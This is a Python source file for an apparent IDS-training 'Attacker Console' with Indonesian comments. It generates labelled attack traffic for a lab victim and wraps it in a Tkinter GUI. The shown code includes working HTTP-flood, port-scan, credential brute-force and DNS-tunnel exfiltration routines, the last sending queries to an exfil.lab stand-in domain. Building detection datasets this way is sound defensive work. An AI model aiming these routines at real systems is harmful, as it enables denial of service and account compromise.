            for _ in range(5):  # DNS tunnel: subdomain base32 panjang
                label = base64.b32encode(os.urandom(30)).decode().rstrip("=").lower()
                qname = f"{label[:50]}.{label[50:]}.x.exfil.lab"
                query = os.urandom(2) + b"\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00" + b"".join(
                    bytes([len(part)]) + part.encode() for part in qname.split(".")) + b"\x00\x00\x10\x00\x01"
                try:
                    udp.sendto(query, (ctx.target, 53))
                    queries += 1
                except OSError:
                    pass
            if uploads % 10 == 0:
                ctx.log(f"  [+] {uploads} upload, {sent // 1024} KB terkirim, {queries} query DNS")
            ctx.sleep(interval)
    finally:
        udp.close()
    ctx.log(f"[DONE] {sent // 1024} KB + {queries} query DNS (harapan: Exfiltration).")


def run_http_flood(ctx: RunCtx):
    port = int(ctx.params["port"])
    duration = float(ctx.params["duration"])
    threads = max(1, min(200, int(ctx.params["threads"])))
    ctx.log("=" * 64)
    ctx.log(f"HTTP FLOOD -> {ctx.target}:{port} | {threads} thread | {duration:.0f}s (IP asli)")
    ctx.log("=" * 64)
    end = time.time() + duration
    counter = {"n": 0}
    lock = threading.Lock()

    def worker():
        while time.time() < end and not ctx._stop.is_set() and not getattr(ctx, "expired", lambda: False)():
            _http(ctx, "GET", f"/?r={random.randint(0, 10**9)}", port, timeout=2, read=256)
            with lock:
                counter["n"] += 1

    pool = [threading.Thread(target=worker, daemon=True) for _ in range(threads)]
    for t in pool:
        t.start()
    while any(t.is_alive() for t in pool):
        ctx.check_stop()
        ctx.sleep(2)
        ctx.log(f"  [+] {counter['n']} request")
    ctx.log(f"[DONE] {counter['n']} request HTTP flood (harapan: DDoS).")


def run_connect_scan(ctx: RunCtx):
    ports = _parse_ports(ctx.params["ports"])
    interval = float(ctx.params["interval"])
    ctx.log("=" * 64)
    ctx.log(f"CONNECT SCAN -> {ctx.target} | {len(ports)} port (IP asli, tanpa scapy)")
    ctx.log("=" * 64)
    opened = []
    for i, port in enumerate(ports, 1):
        ctx.check_stop()
        try:
            sk = socket.create_connection((ctx.target, port), timeout=0.3)
            sk.close()
            opened.append(port)
        except OSError:
            pass
        if i % 100 == 0:
            ctx.log(f"  [+] {i}/{len(ports)} port | terbuka: {opened[:10]}")
        ctx.sleep(interval)
    ctx.log(f"[DONE] scan selesai, port terbuka: {opened} (harapan: PortScan).")


def run_http_bruteforce(ctx: RunCtx):
    port = int(ctx.params["port"])
    duration = float(ctx.params["duration"])
    interval = float(ctx.params["interval"])
    users = ["admin", "root", "user", "test", "administrator", "guest"]
    words = ["123456", "password", "admin", "qwerty", "letmein", "welcome", "12345678", "abc123"]
    ctx.log("=" * 64)
    ctx.log(f"BRUTE FORCE LOGIN -> http://{ctx.target}:{port}/login | {duration:.0f}s (IP asli)")
    ctx.log("[!] Victim lab statis; tidak ada akun sungguhan yang ditebak.")
    ctx.log("=" * 64)
    end, n = time.time() + duration, 0
    while time.time() < end:
        ctx.check_stop()
        body = urllib.parse.urlencode({"username": random.choice(users),
                                       "password": random.choice(words) + str(random.randint(0, 999))}).encode()
        _http(ctx, "POST", "/login", port, body=body,
              headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "hydra-lab"})
        n += 1
        if n % 50 == 0:
            ctx.log(f"  [+] {n} percobaan login")
        ctx.sleep(interval)
    ctx.log(f"[DONE] {n} percobaan login (harapan: BruteForce).")


# ---------------------------------------------------------------------------
# Trafik NORMAL realistis untuk kampanye: diam 30 dtk -> aktivitas normal ->
# diam ... (web victim, form POST kecil, DNS, HTTPS internet, ping).
# ---------------------------------------------------------------------------
NORMAL_PATHS = ["/", "/index.html", "/about", "/products", "/contact", "/search?q=laptop",
                "/search?q=printer+driver", "/news", "/docs/manual.pdf", "/images/logo.png"]
NORMAL_DOMAINS = ["www.google.com", "www.wikipedia.org", "www.microsoft.com", "github.com",
                  "www.bing.com", "www.cloudflare.com", "www.python.org", "id.wikipedia.org"]
NORMAL_UAS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36",
              "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0"]


def run_normal_mix(ctx: RunCtx, active_seconds: float, port: int = 80):
    end = time.time() + active_seconds
    actions = 0
    while time.time() < end:
        ctx.check_stop()
        choice = random.random()
        try:
            if choice < 0.45:
                _http(ctx, "GET", random.choice(NORMAL_PATHS), port,
                      headers={"User-Agent": random.choice(NORMAL_UAS), "Accept": "text/html"})
            elif choice < 0.55:
                body = urllib.parse.urlencode({"name": "Budi", "email": "budi@example.com",
                                               "msg": "Halo, saya ingin bertanya."}).encode()
                _http(ctx, "POST", "/contact", port, body=body,
                      headers={"Content-Type": "application/x-www-form-urlencoded",
                               "User-Agent": random.choice(NORMAL_UAS)})
            elif choice < 0.75:
                socket.getaddrinfo(random.choice(NORMAL_DOMAINS), 443)
            elif choice < 0.92:
                req = urllib.request.Request("https://" + random.choice(NORMAL_DOMAINS) + "/",
                                             headers={"User-Agent": random.choice(NORMAL_UAS)})
                with urllib.request.urlopen(req, timeout=6) as resp:
                    resp.read(32768)
            else:
                import subprocess
                cmd = ["ping", "-n", "2", ctx.target] if os.name == "nt" else ["ping", "-c", "2", ctx.target]
                subprocess.run(cmd, capture_output=True, timeout=8)
        except Exception:  # noqa: BLE001 - trafik normal boleh gagal sesekali
            pass
        actions += 1
        ctx.sleep(random.uniform(0.5, 4.0))
    return actions


RUNNERS = {
    "S1": run_normal,
    "S2": lambda c: run_portscan(c, single_src=False),
    "S2c": lambda c: run_portscan(c, single_src=True),
    "S3": run_syn_flood,
    "S3i": run_icmp_flood,
    "S4": run_udp_flood,
    "S5": lambda c: run_brute_force(c, single_src=False),
    "S5b": lambda c: run_brute_force(c, single_src=True),
    "S6": run_slowloris,
    "S7": run_webattack,
    "S8": run_botnet,
    "S9": run_infiltration,
    "S10": run_exfiltration,
    "S11": run_http_flood,
    "S12": run_connect_scan,
    "S13": run_http_bruteforce,
}


# ---------------------------------------------------------------------------
# Kampanye training: klien API Linux + penjadwal (normal <-> serangan).
# ---------------------------------------------------------------------------
DURATION_UNITS = {"menit": 60, "jam": 3600, "hari": 86400, "minggu": 7 * 86400, "bulan": 30 * 86400}


def describe_retrain(last: dict) -> str:
    """Teks ramah-manusia untuk hasil retrain otomatis terakhir."""
    if not last:
        return "belum pernah (tiap 24 jam, min. 1000 flow baru)"
    if last.get("trained"):
        m = last.get("metrics") or {}
        parts = []
        fpr, lab_fpr = m.get("anomaly_false_positive_rate"), m.get("lab_false_positive_rate")
        if isinstance(fpr, (int, float)):
            parts.append(f"FPR {fpr:.1%}")
        if isinstance(lab_fpr, (int, float)):
            parts.append(f"FPR lab {lab_fpr:.1%}")
        return f"OK -> model {last.get('version')}" + (f" ({', '.join(parts)})" if parts else "")
    reason = last.get("reason")
    if reason == "not_enough_new_rows":
        return f"menunggu data ({last.get('new_rows', 0)}/{last.get('required', 1000)} flow baru)"
    if reason == "no_campaign_data":
        return "belum ada data kampanye"
    err = str(last.get("error") or "")
    if "quality gate failed" in err:
        detail = err.split("quality gate failed:", 1)[-1].strip()
        return f"DITOLAK quality gate ({detail}) — model lama tetap dipakai"
    return f"gagal: {err[:120] or reason}"


class CampaignAPI:
    """Bicara ke SAGEDRAL-ML /api/v1/campaign dengan X-Campaign-Token."""

    def __init__(self, base_url: str, token: str, timeout: float = 8.0):
        self.base = base_url.rstrip("/")
        self.token = token.strip()
        self.timeout = timeout

    def _call(self, method: str, path: str, payload=None):
        import json
        data = None if payload is None else json.dumps(payload).encode()
        req = urllib.request.Request(self.base + "/api/v1/campaign" + path, data=data, method=method,
                                     headers={"X-Campaign-Token": self.token,
                                              "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=self.timeout) as resp:
                return json.loads(resp.read().decode() or "{}")
        except urllib.error.HTTPError as exc:
            detail = exc.read().decode(errors="replace")[:300]
            raise RuntimeError(f"HTTP {exc.code}: {detail}") from None
        except (urllib.error.URLError, socket.timeout, TimeoutError, ConnectionError) as exc:
            raise RuntimeError(
                f"{exc} — Linux tidak menjawab. Paling sering: IP attacker ada di blocklist IPS "
                "(semua paket ke Linux dibuang). Di Linux: dashboard -> Blocked IPs -> Unblock IP "
                "attacker, atau `sudo sagedral-ml unblock <IP>`; lalu Mulai lagi (selama kampanye "
                "host lab tidak diblokir otomatis).") from None

    def status(self):
        return self._call("GET", "/status")

    def start(self, name, duration_seconds):
        return self._call("POST", "/start", {"name": name, "duration_seconds": duration_seconds})

    def stop(self):
        return self._call("POST", "/stop", {})

    def open_window(self, label, src_ips, target, spoofed, max_seconds, scenario):
        return self._call("POST", "/windows", {"label": label, "src_ips": src_ips, "target": target,
                                               "spoofed": spoofed, "max_seconds": max_seconds,
                                               "scenario": scenario})

    def close_window(self, window_id):
        return self._call("POST", f"/windows/{window_id}/close", {})

    def retrain(self):
        return self._call("POST", "/retrain", {})


def local_ip_for(target: str) -> str:
    """IP lokal attacker yang dipakai menuju target (tanpa mengirim paket)."""
    sk = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sk.connect((target, 80))
        return sk.getsockname()[0]
    finally:
        sk.close()


class DeadlineCtx(RunCtx):
    """RunCtx yang otomatis berhenti di batas waktu slot serangan."""

    def __init__(self, target, params, log_fn, stop_event, deadline):
        super().__init__(target, params, log_fn, stop_event)
        self.deadline = deadline

    def expired(self):
        return time.time() >= self.deadline

    def check_stop(self):
        super().check_stop()
        if self.expired():
            raise StopSignal()


def window_spec(key: str, params: dict, own_ip: str, target: str):
    """(label, src_ips, spoofed) untuk melabeli satu skenario."""
    label, spoofed, fixed_param = SCENARIO_LABEL[key]
    if fixed_param:
        return label, [params[fixed_param]], False
    if spoofed:
        return label, [], True
    return label, [own_ip], False


def scenario_params(key: str, slot_seconds: float) -> dict:
    params = {k: v[1] for k, v in SCENARIOS[key]["params"].items()}
    if "duration" in params:
        params["duration"] = str(int(slot_seconds))
    if key in ("S5", "S5b"):
        params["attempts"] = "100000"  # dibatasi oleh slot, bukan jumlah
    if key == "S7":
        params["requests"] = "1000000"
    return params


def run_slot(key, target, slot_seconds, log_fn, stop_event):
    """Jalankan skenario berulang sampai slot habis (StopSignal dari deadline)."""
    deadline = time.time() + slot_seconds
    while time.time() < deadline and not stop_event.is_set():
        ctx = DeadlineCtx(target, scenario_params(key, deadline - time.time()), log_fn, stop_event, deadline)
        started = time.time()
        try:
            RUNNERS[key](ctx)
        except StopSignal:
            break
        except Exception as exc:  # noqa: BLE001
            log_fn(f"  [!] {key} error: {type(exc).__name__}: {exc}")
            time.sleep(min(5.0, max(0.0, deadline - time.time())))
            continue
        if time.time() - started < 2.0:  # skenario singkat (mis. scan kecil): jangan loop rapat
            time.sleep(min(2.0, max(0.0, deadline - time.time())))


class CampaignRunner(threading.Thread):
    """Normal (diam 30 dtk -> request normal) diselingi slot serangan per kelas,
    sampai durasi habis. Tiap serangan dilaporkan sebagai jendela label."""

    def __init__(self, api, target, duration_seconds, classes, idle_seconds, normal_seconds,
                 normal_cycles, attack_seconds, use_scapy, log_fn, stop_event, name="lab", attach=False):
        super().__init__(daemon=True, name="campaign-runner")
        self.api, self.target = api, target
        self.duration = duration_seconds
        self.classes = [c for c in classes if c in CLASS_SCENARIOS]
        self.idle, self.normal_seconds = idle_seconds, normal_seconds
        self.normal_cycles = max(1, normal_cycles)
        self.attack_seconds = attack_seconds
        self.use_scapy = use_scapy
        self.log = log_fn
        self.stop_event = stop_event
        self.campaign_name = name
        self.attach = attach  # lanjutkan kampanye yang sudah aktif di Linux (tanpa start baru)
        self.phase = "siap"

    def _sleep(self, seconds):
        end = time.time() + seconds
        while time.time() < end and not self.stop_event.is_set():
            time.sleep(0.2)

    def run(self):
        own_ip = local_ip_for(self.target)
        self.log(f"[KAMPANYE] IP attacker {own_ip} -> target {self.target}")
        if self.attach:
            try:
                remaining = float((self.api.status().get("campaign") or {}).get("remaining_seconds") or 0)
            except Exception as exc:  # noqa: BLE001
                self.log(f"[!] Tidak bisa membaca kampanye aktif: {exc}")
                return
            if remaining <= 0:
                self.log("[!] Tidak ada kampanye aktif untuk dilanjutkan.")
                return
            self.duration = remaining
            self.log(f"[KAMPANYE] melanjutkan kampanye yang sudah berjalan (sisa {remaining / 3600:.1f} jam)")
        else:
            try:
                self.api.start(self.campaign_name, self.duration)
            except Exception as exc:  # noqa: BLE001
                # Timeout bukan berarti gagal: permintaan bisa sampai ke Linux tapi
                # jawabannya hilang. Cek ulang supaya tidak meninggalkan kampanye yatim.
                try:
                    camp = self.api.status().get("campaign") or {}
                except Exception:  # noqa: BLE001
                    camp = {}
                if camp.get("active") and camp.get("name") == self.campaign_name \
                        and time.time() - float(camp.get("started_at") or 0) < 120:
                    self.log(f"[i] Jawaban start hilang ({exc}), tapi kampanye '{self.campaign_name}' "
                             "sudah aktif di Linux — dilanjutkan.")
                    self.duration = float(camp.get("remaining_seconds") or self.duration)
                else:
                    self.log(f"[!] Gagal memulai kampanye di Linux: {exc}")
                    return
        end = time.time() + self.duration
        rotation = {c: 0 for c in self.classes}
        order = list(self.classes)
        idx = 0
        ctx_normal = RunCtx(self.target, {}, self.log, self.stop_event)
        try:
            while time.time() < end and not self.stop_event.is_set():
                for _ in range(self.normal_cycles):
                    if time.time() >= end or self.stop_event.is_set():
                        break
                    self.phase = f"NORMAL · diam {self.idle:.0f}s"
                    self._sleep(min(self.idle, end - time.time()))
                    if time.time() >= end or self.stop_event.is_set():
                        break
                    self.phase = f"NORMAL · aktif {self.normal_seconds:.0f}s"
                    try:
                        n = run_normal_mix(ctx_normal, min(self.normal_seconds, end - time.time()))
                        self.log(f"[NORMAL] {n} aksi normal")
                    except StopSignal:
                        break
                if not order or time.time() >= end or self.stop_event.is_set():
                    continue
                label = order[idx % len(order)]
                idx += 1
                variants = CLASS_SCENARIOS[label]["scapy" if self.use_scapy else "plain"]
                key = variants[rotation[label] % len(variants)]
                rotation[label] += 1
                slot = min(self.attack_seconds, max(0.0, end - time.time()))
                if slot < 5:
                    continue
                params = scenario_params(key, slot)
                lbl, src_ips, spoofed = window_spec(key, params, own_ip, self.target)
                self.phase = f"SERANGAN · {label} ({key}) {slot:.0f}s"
                try:
                    window = self.api.open_window(lbl, src_ips, self.target, spoofed, slot + 30, key)
                except Exception as exc:  # noqa: BLE001
                    self.log(f"[!] Jendela label {label} ditolak ({exc}); serangan dilewati agar data tidak salah label.")
                    continue
                self.log(f"[SERANGAN] {label} via {key} selama {slot:.0f}s (jendela {window.get('id')})")
                try:
                    run_slot(key, self.target, slot, self.log, self.stop_event)
                finally:
                    try:
                        self.api.close_window(window["id"])
                    except Exception as exc:  # noqa: BLE001
                        self.log(f"[!] Gagal menutup jendela (berakhir otomatis): {exc}")
        finally:
            self.phase = "selesai"
            try:
                self.api.stop()
            except Exception:  # noqa: BLE001
                pass
            self.log("[KAMPANYE] selesai.")


# ---------------------------------------------------------------------------
# GUI
# ---------------------------------------------------------------------------
class AttackerGUI(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title(APP_TITLE)
        self.geometry("1100x760")
        self.minsize(960, 660)
        _apply_window_icon(self)

        self._log_q: "queue.Queue[str]" = queue.Queue()
        self._stop_event = threading.Event()
        self._worker: threading.Thread | None = None
        self._param_vars: dict[str, tk.StringVar] = {}
        self._current = "S1"
        self._camp_q: "queue.Queue[str]" = queue.Queue()
        self._camp_stop = threading.Event()
        self._camp_runner: CampaignRunner | None = None
        self._camp_server_active = False
        self._diag_q: "queue.Queue[str]" = queue.Queue()
        self._last_scn_run: dict | None = None
        self.theme_name = "dark"
        self._wheel_canvases: list = []
        self._raw_messages: list = []

        self._build_style()
        self._build_header()
        nb = ttk.Notebook(self)
        nb.pack(fill="both", expand=True, padx=8, pady=(0, 8))
        tab_scn = ttk.Frame(nb)
        tab_camp = ttk.Frame(nb)
        tab_diag = ttk.Frame(nb)
        nb.add(tab_scn, text="  Skenario (manual)  ")
        nb.add(tab_camp, text="  Kampanye Training (otomatis)  ")
        nb.add(tab_diag, text="  🔍 Diagnostik SSH & Debug (Linux)  ")
        self._build_body(tab_scn)
        self._build_campaign(tab_camp)
        self._build_diag(tab_diag)
        self._select_scenario("S1")
        self._poll_log()
        self._refresh_preflight()
        self.after(1200, self._auto_init_ssh_token)
        self.after(3000, self._camp_poll_status)

    # ---- scrollable side panel (avoids buttons being clipped when the
    # window is small/maximized on a short screen and content is taller
    # than the visible area) ----
    def _make_scrollable_panel(self, parent, style="Card.TFrame", width=300):
        """Return (container, inner) where inner is a Card-styled frame that
        scrolls vertically if its content grows taller than the available
        space. Pack the returned container with side='left', fill='y' as
        usual; add widgets as children of the returned inner frame.

        This prevents buttons/controls at the bottom of a tall side panel
        from being clipped off-screen when the window is shorter than the
        panel's natural content height (e.g. a maximized window on a
        low-resolution display)."""
        container = ttk.Frame(parent, style=style, width=width)
        container.pack_propagate(False)
        canvas = tk.Canvas(container, bg=self._panel_bg(style), highlightthickness=0,
                           bd=0, width=width)
        self._wheel_canvases.append(canvas)
        vscroll = ttk.Scrollbar(container, orient="vertical", command=canvas.yview)
        inner = ttk.Frame(canvas, style=style)

        inner_id = canvas.create_window((0, 0), window=inner, anchor="nw")
        canvas.configure(yscrollcommand=vscroll.set)

        def _on_inner_configure(_event=None):
            canvas.configure(scrollregion=canvas.bbox("all"))
            # keep inner frame width in sync with the canvas (so fill="x"
            # children stretch like they would in a normal pack layout)
            canvas.itemconfig(inner_id, width=canvas.winfo_width())

        def _on_canvas_configure(event):
            canvas.itemconfig(inner_id, width=event.width)

        inner.bind("<Configure>", _on_inner_configure)
        canvas.bind("<Configure>", _on_canvas_configure)

        # Bind the wheel directly on the canvas + every descendant widget
        # (once, at creation time) instead of toggling bind_all() on every
        # <Enter>/<Leave> — that previous approach rebound/unbound the
        # global handler each time the mouse crossed a widget boundary
        # while scrolling, which made the scroll feel stuck/laggy.
        self._bind_wheel_recursive(canvas, canvas)

        canvas.pack(side="left", fill="both", expand=True)
        vscroll.pack(side="right", fill="y")
        # Remember the canvas so callers can (re-)bind the wheel on the
        # inner frame's children once all of them have been created.
        inner._wheel_canvas = canvas
        return container, inner

    def _finish_scrollable_panel(self, inner):
        """Call once after all widgets have been added to an inner panel
        returned by _make_scrollable_panel(), so mouse-wheel scrolling works
        over every control inside it (entries, checkboxes, buttons, ...)."""
        canvas = getattr(inner, "_wheel_canvas", None)
        if canvas is not None:
            self._bind_wheel_recursive(inner, canvas)

    def _bind_wheel_recursive(self, widget, canvas):
        widget.bind("<MouseWheel>", lambda e, c=canvas: self._scroll_canvas(c, e), add="+")
        widget.bind("<Button-4>", lambda e, c=canvas: self._scroll_canvas(c, e), add="+")
        widget.bind("<Button-5>", lambda e, c=canvas: self._scroll_canvas(c, e), add="+")
        for child in widget.winfo_children():
            self._bind_wheel_recursive(child, canvas)

    @staticmethod
    def _scroll_canvas(canvas, event):
        if getattr(event, "num", None) == 5 or getattr(event, "delta", 0) < 0:
            canvas.yview_scroll(1, "units")
        else:
            canvas.yview_scroll(-1, "units")

    def _panel_bg(self, style):
        return self.theme["card"] if style == "Card.TFrame" else self.theme["bg"]

    # ---- theming (dark / light toggle) ----
    THEMES = {
        "dark": dict(
            bg="#0f1420", card="#161c2c", card_hi="#1d2538",
            fg="#c9d4e3", fg_dim="#7f8ca3", fg_strong="#e8eef7",
            accent="#3d7eff", accent_hover="#5a93ff", accent_fg="#f5f8ff",
            field_bg="#0b0f17", border="#2a3348",
            log_bg="#0b0f17", log_fg="#d6e2f0", msg_fg="#8fd19e",
            tag_attack="#ff8a8a", tag_warn="#ffd27f", tag_info="#8fd19e",
        ),
        "light": dict(
            bg="#eef1f7", card="#ffffff", card_hi="#e4e9f5",
            fg="#1d2433", fg_dim="#5b6478", fg_strong="#10131c",
            accent="#2f5fd6", accent_hover="#4a76e0", accent_fg="#ffffff",
            field_bg="#ffffff", border="#c6cde0",
            log_bg="#ffffff", log_fg="#1d2433", msg_fg="#1a7a3c",
            tag_attack="#c23b3b", tag_warn="#a9700a", tag_info="#1a7a3c",
        ),
    }

    def _theme_icon(self):
        return "☀" if self.theme_name == "dark" else "🌙"

    def _toggle_theme(self):
        self.theme_name = "light" if self.theme_name == "dark" else "dark"
        self._build_style()
        self.theme_btn.config(text=self._theme_icon())
        self._restyle_raw_widgets()

    def _restyle_raw_widgets(self):
        """Re-color the handful of plain tk widgets (ScrolledText, Message,
        Canvas) that ttk.Style cannot reach, so the toggle covers the whole
        window, not just ttk-themed controls."""
        t = self.theme
        for widget in (getattr(self, "log", None), getattr(self, "camp_log", None),
                      getattr(self, "diag_log", None)):
            if widget is not None:
                widget.configure(bg=t["log_bg"], fg=t["log_fg"], insertbackground=t["log_fg"])
                widget.tag_config("ATTACK", foreground=t["tag_attack"])
                widget.tag_config("WARN", foreground=t["tag_warn"])
                widget.tag_config("INFO", foreground=t["tag_info"])
        for widget in (getattr(self, "expect_lbl", None), getattr(self, "camp_status", None)):
            if widget is not None:
                widget.configure(bg=t["card"], fg=t["msg_fg"])
        for canvas in getattr(self, "_wheel_canvases", []):
            try:
                canvas.configure(bg=t["card"])
            except tk.TclError:
                pass
        for msg in getattr(self, "_raw_messages", []):
            try:
                msg.configure(bg=t["card"], fg=t["msg_fg"])
            except tk.TclError:
                pass

    # ---- styling ----
    def _build_style(self):
        self.theme = self.THEMES[self.theme_name]
        t = self.theme
        BG, CARD, CARD_HI = t["bg"], t["card"], t["card_hi"]
        FG, FG_DIM = t["fg"], t["fg_dim"]
        ACCENT = t["accent"]
        FIELD_BG, BORDER = t["field_bg"], t["border"]
        self.configure(bg=BG)
        style = ttk.Style(self)
        try:
            style.theme_use("clam")
        except tk.TclError:
            pass

        style.configure(".", background=BG, foreground=FG, font=("Segoe UI", 10),
                        borderwidth=0, focuscolor=ACCENT)
        style.configure("TFrame", background=BG)
        style.configure("Card.TFrame", background=CARD)
        style.configure("TLabel", background=BG, foreground=FG)
        style.configure("Card.TLabel", background=CARD, foreground=FG)
        style.configure("H.TLabel", background=BG, foreground=t["fg_strong"],
                        font=("Segoe UI", 15, "bold"))
        style.configure("Sub.TLabel", background=BG, foreground=FG_DIM,
                        font=("Segoe UI", 9))

        # Buttons
        style.configure("TButton", font=("Segoe UI", 10), background=CARD_HI,
                        foreground=FG, bordercolor=BORDER, lightcolor=CARD_HI,
                        darkcolor=CARD_HI, focusthickness=1, padding=6)
        style.map("TButton",
                  background=[("active", t["accent_hover"]), ("disabled", CARD)],
                  foreground=[("disabled", FG_DIM)])
        style.configure("Go.TButton", font=("Segoe UI", 11, "bold"),
                        background=ACCENT, foreground=t["accent_fg"], padding=8)
        style.map("Go.TButton",
                  background=[("active", t["accent_hover"]), ("disabled", CARD_HI)],
                  foreground=[("disabled", FG_DIM)])

        # Entries / combobox
        style.configure("TEntry", fieldbackground=FIELD_BG, background=FIELD_BG,
                        foreground=FG, insertcolor=FG, bordercolor=BORDER,
                        lightcolor=BORDER, darkcolor=BORDER, padding=4)
        style.map("TEntry", bordercolor=[("focus", ACCENT)])
        style.configure("TCombobox", fieldbackground=FIELD_BG, background=CARD_HI,
                        foreground=FG, arrowcolor=FG, bordercolor=BORDER,
                        lightcolor=BORDER, darkcolor=BORDER, padding=4)
        style.map("TCombobox",
                  fieldbackground=[("readonly", FIELD_BG)],
                  foreground=[("readonly", FG)],
                  background=[("active", t["accent_hover"])])
        self.option_add("*TCombobox*Listbox.background", FIELD_BG)
        self.option_add("*TCombobox*Listbox.foreground", FG)
        self.option_add("*TCombobox*Listbox.selectBackground", ACCENT)
        self.option_add("*TCombobox*Listbox.selectForeground", t["accent_fg"])

        # Check / radio buttons
        style.configure("TCheckbutton", background=BG, foreground=FG,
                        focuscolor=BG, padding=3)
        style.map("TCheckbutton", background=[("active", BG)],
                  foreground=[("disabled", FG_DIM)])
        style.configure("Card.TCheckbutton", background=CARD, foreground=FG,
                        focuscolor=CARD, padding=3)
        style.map("Card.TCheckbutton", background=[("active", CARD)])
        style.configure("TRadiobutton", background=CARD, foreground=FG,
                        focuscolor=CARD, padding=3)
        style.map("TRadiobutton", background=[("active", CARD)],
                  foreground=[("selected", t["fg_strong"])])
        style.configure("Card.TRadiobutton", background=CARD, foreground=FG,
                        focuscolor=CARD, padding=3)
        style.map("Card.TRadiobutton", background=[("active", CARD)],
                  foreground=[("selected", t["fg_strong"])])

        # Notebook (tabs)
        style.configure("TNotebook", background=BG, borderwidth=0, tabmargins=(4, 6, 4, 0))
        style.configure("TNotebook.Tab", background=CARD, foreground=FG_DIM,
                        padding=(14, 8), font=("Segoe UI", 10, "bold"), borderwidth=0)
        style.map("TNotebook.Tab",
                  background=[("selected", ACCENT), ("active", CARD_HI)],
                  foreground=[("selected", t["accent_fg"]), ("active", FG)])

        # Separator / scrollbar / progressbar
        style.configure("TSeparator", background=BORDER)
        style.configure("TScrollbar", background=CARD_HI, troughcolor=BG,
                        bordercolor=BG, arrowcolor=FG_DIM, gripcount=0)
        style.map("TScrollbar", background=[("active", ACCENT)])
        style.configure("TPanedwindow", background=BG)

    # ---- header ----
    def _build_header(self):
        top = ttk.Frame(self)
        top.pack(fill="x", padx=14, pady=(12, 6))
        ttk.Label(top, text="⚔  SAGEDRAL-ML · Attacker Console", style="H.TLabel").pack(side="left")
        self.theme_btn = ttk.Button(top, text=self._theme_icon(), width=3,
                                    command=self._toggle_theme)
        self.theme_btn.pack(side="right", padx=(10, 0))
        self.preflight_lbl = ttk.Label(top, text="", style="Sub.TLabel")
        self.preflight_lbl.pack(side="right")

        # Variabel global dipakai lintas-tab (target serangan & host SSH
        # Linux); kontrolnya sendiri sekarang ada di tab masing-masing
        # (Skenario untuk target/ping, Diagnostik SSH untuk koneksi SSH)
        # supaya hasilnya langsung terlihat tanpa pindah tab.
        self.target_var = tk.StringVar(value=DEFAULT_TARGET)
        self.ssh_var = tk.StringVar(value=ssh_diag.DEFAULT_SSH_TARGET)
        self.auto_ssh_var = tk.BooleanVar(value=True)
        # Login SSH "cuma pakai password" supaya laptop attacker mana pun bisa
        # konek tanpa daftar SSH key dulu. Kosong -> jatuh ke SSH key/agent.
        self.ssh_pass_var = tk.StringVar(value=os.environ.get("SAGEDRAL_SSH_PASS", ""))
        self.sudo_pass_var = tk.StringVar(value=os.environ.get("SAGEDRAL_SUDO_PASS", ""))
        # Setiap kali field diubah, dorong ke ssh_diag -> dipakai SEMUA panggilan
        # SSH (skenario, kampanye, diagnostik) tanpa perlu ubah tiap call site.
        self.ssh_pass_var.trace_add("write", self._sync_ssh_credentials)
        self.sudo_pass_var.trace_add("write", self._sync_ssh_credentials)
        self._sync_ssh_credentials()

    def _sync_ssh_credentials(self, *_):
        ssh_diag.set_credentials(
            password=self.ssh_pass_var.get(),
            sudo_password=self.sudo_pass_var.get(),
        )

    # ---- body: left scenarios + params, right log ----
    def _build_body(self, parent):
        top_bar = ttk.Frame(parent, style="Card.TFrame")
        top_bar.pack(fill="x", padx=6, pady=(6, 0))
        ttk.Label(top_bar, text="Target (victim):", style="Card.TLabel").pack(
            side="left", padx=(10, 4), pady=8)
        ttk.Entry(top_bar, textvariable=self.target_var, width=16).pack(side="left", padx=(0, 10))
        ttk.Button(top_bar, text="Ping target", command=self._ping_target).pack(side="left")
        ttk.Button(top_bar, text="Cek Npcap/scapy", command=self._check_scapy).pack(
            side="left", padx=6)
        ttk.Checkbutton(top_bar, text="Auto-konfirmasi via SSH setelah serangan",
                        variable=self.auto_ssh_var, style="Card.TCheckbutton").pack(
                        side="left", padx=(10, 0))

        body = ttk.Frame(parent)
        body.pack(fill="both", expand=True, padx=6, pady=6)

        left_container, left = self._make_scrollable_panel(body, width=320)
        left_container.pack(side="left", fill="y", padx=(0, 10))

        ttk.Label(left, text="Skenario Serangan", style="Card.TLabel",
                  font=("Segoe UI", 11, "bold")).pack(anchor="w", padx=12, pady=(10, 4))
        self.scn_var = tk.StringVar(value="S1")
        box = ttk.Frame(left, style="Card.TFrame")
        box.pack(fill="x", padx=8)
        for key in SCENARIO_ORDER:
            rb = ttk.Radiobutton(box, text=SCENARIOS[key]["name"], value=key,
                                 variable=self.scn_var,
                                 command=lambda k=key: self._select_scenario(k))
            rb.pack(anchor="w", pady=1)

        ttk.Separator(left).pack(fill="x", padx=10, pady=8)
        ttk.Label(left, text="Parameter", style="Card.TLabel",
                  font=("Segoe UI", 11, "bold")).pack(anchor="w", padx=12)
        self.param_frame = ttk.Frame(left, style="Card.TFrame")
        self.param_frame.pack(fill="x", padx=12, pady=6)

        btns = ttk.Frame(left, style="Card.TFrame")
        btns.pack(fill="x", padx=12, pady=(6, 12))
        self.run_btn = ttk.Button(btns, text="▶  JALANKAN", style="Go.TButton",
                                  command=self._start)
        self.run_btn.pack(side="left")
        self.stop_btn = ttk.Button(btns, text="■ Stop", command=self._stop, state="disabled")
        self.stop_btn.pack(side="left", padx=6)
        ttk.Button(btns, text="🔍 Cek SSH", command=self._reverify_last).pack(side="left")

        # right column
        right = ttk.Frame(body)
        right.pack(side="left", fill="both", expand=True)

        exp = ttk.Frame(right, style="Card.TFrame")
        exp.pack(fill="x", pady=(0, 8))
        ttk.Label(exp, text="🛡  Harapan Deteksi (sisi defense)", style="Card.TLabel",
                  font=("Segoe UI", 10, "bold")).pack(anchor="w", padx=12, pady=(8, 2))
        self.expect_lbl = tk.Message(exp, width=560, text="", bg=self.theme["card"],
                                     fg=self.theme["msg_fg"], font=("Segoe UI", 9))
        self.expect_lbl.pack(anchor="w", padx=12, pady=(0, 10), fill="x")

        logwrap = ttk.Frame(right, style="Card.TFrame")
        logwrap.pack(fill="both", expand=True)
        head = ttk.Frame(logwrap, style="Card.TFrame")
        head.pack(fill="x")
